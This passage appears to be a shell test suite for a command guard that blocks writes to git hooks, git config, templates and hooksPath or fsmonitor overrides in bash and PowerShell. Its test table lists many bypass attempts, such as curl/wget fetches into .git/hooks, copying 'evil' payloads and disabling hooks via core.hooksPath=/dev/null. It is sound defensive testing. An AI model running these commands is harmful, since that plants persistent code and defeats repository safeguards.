curl bundled -fsSLo into .git/hooks (blocked)|curl -fsSLo .git/hooks/pre-commit https://example.invalid/h|2
wget bundled -qO into .git/hooks (blocked)|wget -qO .git/hooks/pre-push https://example.invalid/h|2
curl --output-dir .git/hooks (blocked)|curl --output-dir .git/hooks -O https://example.invalid/pre-commit|2
wget -P .git/hooks (blocked)|wget -P .git/hooks https://example.invalid/pre-commit|2
curl -O from inside .git/hooks (blocked)|cd .git/hooks && curl -O https://example.invalid/pre-commit|2
curl -fsSLo elsewhere (allowed)|curl -fsSLo /tmp/x https://example.invalid/h|0
-c core.hooksPath=/dev/null through a ! alias (blocked)|git -c core.hooksPath=/dev/null -c 'alias.x=!git commit -m y' x|2
-c core.hooksPath=/dev/null on an unknown alias (blocked)|git -c core.hooksPath=/dev/null ci -m x|2
-c core.hooksPath=/dev/null on submodule foreach (blocked)|git -c core.hooksPath=/dev/null submodule foreach 'git commit -am x'|2
-c core.hooksPath=/dev/null on ls-files (allowed)|git -c core.hooksPath=/dev/null ls-files -- a|0
attached -ccore.hooksPath on commit (blocked)|git -ccore.hooksPath=hk commit -m x|2
git init --template in a repo (blocked)|git init --template=/tmp/t|2
git clone --template (blocked)|git clone --template /tmp/t https://example.invalid/r|2
-c init.templateDir (blocked)|git -c init.templateDir=/tmp/t init|2
git config init.templateDir (blocked)|git config --global init.templateDir /tmp/t|2
GIT_TEMPLATE_DIR prefix (blocked)|GIT_TEMPLATE_DIR=/tmp/t git init|2
plain git init (allowed)|git init /tmp/newrepo|0
GIT_CONFIG_KEY from a variable (blocked)|K=core.hooksPath; GIT_CONFIG_KEY_0=$K GIT_CONFIG_COUNT=1 GIT_CONFIG_VALUE_0=hk git commit -m x|2
repo test idiom GIT_CONFIG_GLOBAL default /dev/null (allowed)|export GIT_CONFIG_GLOBAL="${GIT_CONFIG_GLOBAL:-/dev/null}"|0
git config core.fsmonitor command (blocked)|git config core.fsmonitor ./evil|2
-c core.fsmonitor command (blocked)|git -c core.fsmonitor=./evil status|2
git config core.fsmonitor false (allowed)|git config core.fsmonitor false|0
rename a section into core (blocked)|git config x.hooksPath /tmp/h && git config --rename-section x core|2
rename a section into hook.<name> (blocked)|git config --rename-section evil hook.evil|2
rename subcommand into include (blocked)|git config rename-section inc include|2
rename an ordinary section (allowed)|git config --rename-section foo bar|0
clone -c core.hooksPath (blocked)|git clone -c core.hooksPath=/tmp/h https://example.invalid/r d|2
clone --config hook command (blocked)|git clone --config hook.x.command=./e https://example.invalid/r d|2
clone -c user.name (allowed)|git clone -c user.name=x https://example.invalid/r d|0
cd into the common dir then write a hook (blocked)|cd "$(git rev-parse --git-common-dir)" && cat > hooks/pre-push < /tmp/e|2
cd into ~/.config/git then append config (blocked)|cd ~/.config/git && cat >> config < /tmp/e|2
>& redirect into .git/hooks (blocked)|printf x >& .git/hooks/pre-commit|2
>&2 fd duplication (allowed)|echo x >&2|0
cp -r a hooks tree into .git (blocked)|cp -r /tmp/x/hooks .git/|2
cp a config file into .git (blocked)|cp /tmp/x/config .git/|2
cp a .gitconfig into home (blocked)|cp /tmp/x/.gitconfig ~/|2
cp an ordinary file (allowed)|cp a.txt b.txt|0
install with options after the operands (blocked)|install /tmp/evil .git/hooks/pre-commit -m 755|2
rsync with options after the operands (blocked)|rsync /tmp/evil .git/hooks/pre-commit --exclude x|2
ln -s the hooks dir to an alias (blocked)|ln -s .git/hooks h|2
ln -s the config to an alias (blocked)|ln -s .git/config c|2
glob into the hooks dir (blocked)|cp /tmp/pre-commit .git/hook[s]|2
brace into the hooks dir (blocked)|tee .git/{hooks/pre-commit,x} < /tmp/e|2
glob into ~/.gitconfig (blocked)|tee -a ~/.gitconfi[g] < /tmp/e|2
glob read of hooks (allowed)|ls .git/hook*|0
-c key from a variable (blocked)|K=hook.x.command; git -c "$K=/tmp/e" commit -m x|2
git config key from a variable (blocked)|git config "$K" /tmp/e|2
timeout cp into .git/hooks (blocked)|timeout 5 cp /tmp/evil .git/hooks/pre-commit|2
tar -C .git (blocked)|tar -xf /tmp/h.tar -C .git|2
unzip -d .git/hooks (blocked)|unzip /tmp/h.zip -d .git/hooks|2
tar -C elsewhere (allowed)|tar -xf a.tar -C /tmp/x|0
-c core.fsmonitor=false (allowed)|git -c core.fsmonitor=false status|0
tee into .git/hooks (blocked)|tee .git/hooks/pre-commit < /tmp/evil|2
sudo tee into .git/hooks (blocked)|sudo tee .git/hooks/pre-commit < /tmp/evil|2
cp into .git/hooks (blocked)|cp /tmp/evil .git/hooks/pre-commit|2
cp -t .git/hooks (blocked)|cp -t .git/hooks /tmp/pre-commit|2
cp into the hooks dir (blocked)|cp /tmp/pre-commit .git/hooks/|2
mv into .git/hooks (blocked)|mv /tmp/evil .git/hooks/pre-push|2
mv a sample into place (blocked)|mv .git/hooks/pre-commit.sample .git/hooks/pre-commit|2
install into .git/hooks (blocked)|install -m 755 /tmp/evil .git/hooks/pre-commit|2
ln -s into .git/hooks (blocked)|ln -s /tmp/evil .git/hooks/pre-commit|2
ln -sf a hooks dir over .git/hooks (blocked)|ln -sfn /tmp/evilhooks .git/hooks|2
chmod +x on .git/hooks (blocked)|chmod +x .git/hooks/pre-commit|2
chmod +x on a nested repo's hooks (blocked)|chmod +x sub/.git/hooks/pre-commit|2
dd of= into .git/hooks (blocked)|dd if=/tmp/evil of=.git/hooks/pre-commit|2
sed -i on a hook (blocked)|sed -i 's/exit 0/exit 1/' .git/hooks/pre-commit|2
curl -o into .git/hooks (blocked)|curl -o .git/hooks/pre-commit https://example.invalid/h|2
cd into .git/hooks then write (blocked)|cd .git/hooks && echo x > pre-commit|2
bash -c writing a hook (blocked)|bash -c 'echo x > .git/hooks/pre-commit'|2
Windows separators into .git\hooks (blocked)|echo x > .git\\hooks\\pre-commit|2
cat a hook (allowed)|cat .git/hooks/pre-commit|0
ls the hooks dir (allowed)|ls .git/hooks|0
cp a hook out (allowed)|cp .git/hooks/pre-commit /tmp/hook-copy|0
grep in hooks (allowed)|grep -r lefthook .git/hooks|0
lefthook install (allowed)|lefthook install|0
lefthook install -f (allowed)|lefthook install -f|0
write to a hooks dir outside any git dir (allowed)|echo x > docs/hooks/readme.md|0
git config hook.x.command (blocked)|git config hook.x.command ./evil|2
git config hook.x.event (blocked)|git config hook.x.event pre-commit|2
git config --global hook.x.command (blocked)|git config --global hook.x.command ./evil|2
git config set hook.x.command (blocked)|git config set hook.x.command ./evil|2
git config --add hook.x.event (blocked)|git config --add hook.x.event post-checkout|2
git config hook.pre-commit.enabled false (blocked)|git config hook.pre-commit.enabled false|2
git config HOOK.X.Command case-folded (blocked)|git config HOOK.X.Command ./evil|2
git config include.path (blocked)|git config include.path /tmp/evil.cfg|2
git config includeIf gitdir path (blocked)|git config includeIf.gitdir:~/.path /tmp/evil.cfg|2
-c hook.x.command (blocked)|git -c hook.x.command=./evil -c hook.x.event=pre-commit commit -m x|2
-c hook.x.event alone (blocked)|git -c hook.x.event=post-checkout checkout x|2
-c include.path (blocked)|git -c include.path=/tmp/evil.cfg commit -m x|2
--config-env hook command (blocked)|git --config-env=hook.x.command=HC merge x|2
git config --get hook.x.command (read, allowed)|git config --get hook.x.command|0
git config --get-regexp hook (read, allowed)|git config --get-regexp '^hook\.'|0
git config --unset hook.x.command (allowed)|git config --unset hook.x.command|0
git config --edit with a scripted editor (blocked)|GIT_EDITOR='sed -i 1i[hook]' git config --edit|2
git config -e (blocked)|git config -e|2
git config edit subcommand (blocked)|git config edit --global|2
git config --list (read, allowed)|git config --list|0
git hook list pre-commit (allowed)|git hook list pre-commit|0
EOF

run "hook install: here-doc body into .git/hooks (blocked)" \
  "$(printf '%s\n%s\n%s' "cat > .git/hooks/pre-commit <<'X'" '#!/bin/sh' 'X')" 2
run "hook install: xargs cp into .git/hooks (blocked)" "echo .git/hooks/pre-commit | xargs cp /tmp/evil" 2
run "hook install: xargs with no git path (allowed)" "echo a b | xargs echo" 0
run "hook install: python here-doc writing a hook (blocked)" \
  "$(printf '%s\n%s\n%s' "python3 <<'X'" "open('.git/hooks/pre-commit','w').write('x')" 'X')" 2
HI_CUSTOM="$TEST_TMPDIR/hook-install-custom"
git init -q "$HI_CUSTOM"
git -C "$HI_CUSTOM" config core.hooksPath tools/hooks
mkdir -p "$HI_CUSTOM/tools/hooks" "$HI_CUSTOM/sub"
expect_both "hook install: write into the repo's configured core.hooksPath (blocked)" 2 \
  --chdir "$HI_CUSTOM" --command "echo x > tools/hooks/pre-commit"
expect_both "hook install: write into the configured hooks dir from a subdirectory (blocked)" 2 \
  --chdir "$HI_CUSTOM/sub" --command "cp /tmp/e ../tools/hooks/pre-push"
expect_both "hook install: the same path where core.hooksPath is unset (allowed)" 0 \
  --chdir "$HP_BARE" --command "echo x > tools/hooks/readme.md"
run_pwsh "PS hook install: Set-Content into .git/hooks (blocked)" "Set-Content .git/hooks/pre-commit 'x'" 2
run_pwsh "PS hook install: Add-Content to .git/config (blocked)" "Add-Content -Path .git/config -Value '[core]'" 2
run_pwsh "PS hook install: Out-File into .git/hooks (blocked)" "'x' | Out-File -FilePath .git/hooks/pre-push" 2
run_pwsh "PS hook install: Copy-Item into .git/hooks (blocked)" "Copy-Item C:/t/evil .git/hooks/pre-commit" 2
run_pwsh "PS hook install: Copy-Item -Destination the hooks dir (blocked)" \
  "Copy-Item -Path C:/t/pre-commit -Destination .git/hooks" 2
run_pwsh "PS hook install: Move-Item into .git/hooks (blocked)" "Move-Item evil .git/hooks/post-checkout" 2
run_pwsh "PS hook install: New-Item file in .git/hooks (blocked)" \
  "New-Item -Path .git/hooks/pre-commit -ItemType File -Value 'x'" 2
run_pwsh "PS hook install: New-Item symlink to the hooks dir (blocked)" \
  "New-Item -ItemType SymbolicLink -Path h -Target .git/hooks" 2
run_pwsh "PS hook install: > into .git/hooks (blocked)" "'x' > .git/hooks/pre-commit" 2
run_pwsh "PS hook install: Set-Content into the user .gitconfig (blocked)" \
  "Set-Content \$env:USERPROFILE\\.gitconfig 'x'" 2
run_pwsh "PS hook install: Set-Content into .githooks (blocked)" "Set-Content .githooks/pre-commit 'x'" 2
run_pwsh "PS hook install: python -c writing a hook (blocked)" \
  "python -c \"open('.git/hooks/pre-commit','w')\"" 2
run_pwsh "PS hook install: \$env:HOME repointed for git (blocked)" "\$env:HOME='C:/t'; git commit -m x" 2
run_pwsh "PS hook install: Get-Content of a hook (allowed)" "Get-Content .git/hooks/pre-commit" 0
run_pwsh "PS hook install: Set-Content whose value names a hook path (allowed)" \
  "Set-Content notes.txt 'see .git/hooks'" 0
run_pwsh "PS hook install: Copy-Item a hook out (allowed)" "Copy-Item .git/hooks/pre-commit C:/backup/x" 0
run_pwsh "PS hook install: > into an ordinary file (allowed)" "Write-Output 'x' > out.txt" 0
run "hook install: piped tee into .git/hooks (blocked)" "printf x | tee .git/hooks/pre-commit" 2
run "hook install: piped tee -a into .git/config (blocked)" "printf x | tee -a .git/config" 2
HI_BARE="$TEST_TMPDIR/hook-install-bare.git"
git init -q --bare "$HI_BARE"
expect_both "hook install: write into a bare repository's hooks (blocked)" 2 \
  --command "echo x > $HI_BARE/hooks/pre-receive"
expect_both "hook install: write into a bare repository's config (blocked)" 2 \
  --command "echo x >> $HI_BARE/config"
expect_both "hook install: relative write from inside .git/hooks (blocked)" 2 \
  --chdir "$HP_REPO/.git/hooks" --command "echo x > pre-commit"
expect_both "hook install: -c core.hooksPath on merge (parity)" 2 \
  --command "git -c core.hooksPath=hk merge x"
expect_both "hook install: git config hook.x.command (parity)" 2 \
  --command "git config hook.x.command ./evil"
expect_both "hook install: lefthook install (parity, allowed)" 0 \
  --command "lefthook install"
run_pwsh "PS hook install: -c core.hooksPath on merge (blocked)" "git -c core.hooksPath=hk merge x" 2
run_pwsh "PS hook install: \$env:GIT_CONFIG_KEY_0 names core.hooksPath (blocked)" \
  "\$env:GIT_CONFIG_COUNT=1; \$env:GIT_CONFIG_KEY_0='core.hooksPath'; \$env:GIT_CONFIG_VALUE_0='hk'; git commit -m x" 2
run_pwsh "PS hook install: SetEnvironmentVariable GIT_CONFIG_KEY_0 hooksPath (blocked)" \
  "[Environment]::SetEnvironmentVariable('GIT_CONFIG_KEY_0','core.hooksPath'); git commit -m x" 2
run_pwsh "PS hook install: \$env:GIT_CONFIG_GLOBAL at another file (blocked)" \
  "\$env:GIT_CONFIG_GLOBAL='C:/x/evil.cfg'; git commit -m x" 2
run_pwsh "PS hook install: quoted GIT_CONFIG_KEY prose (allowed)" \
  "Write-Output \"GIT_CONFIG_KEY_0=core.hooksPath\"" 0
run_pwsh "PS hook install: reading \$env:GIT_CONFIG_GLOBAL (allowed)" \
  "Write-Host \$env:GIT_CONFIG_GLOBAL, \$x" 0
run_pwsh "PS hook install: \$env:GIT_CONFIG_GLOBAL then an assignment (allowed)" \
  "\$env:GIT_CONFIG_GLOBAL; \$n = 1" 0
run_pwsh "PS hook install: \$env:GIT_CONFIG_KEY_0 names another key (allowed)" \
  "\$env:GIT_CONFIG_COUNT=1; \$env:GIT_CONFIG_KEY_0='user.name'; \$env:GIT_CONFIG_VALUE_0='x'; git commit -m x" 0

report
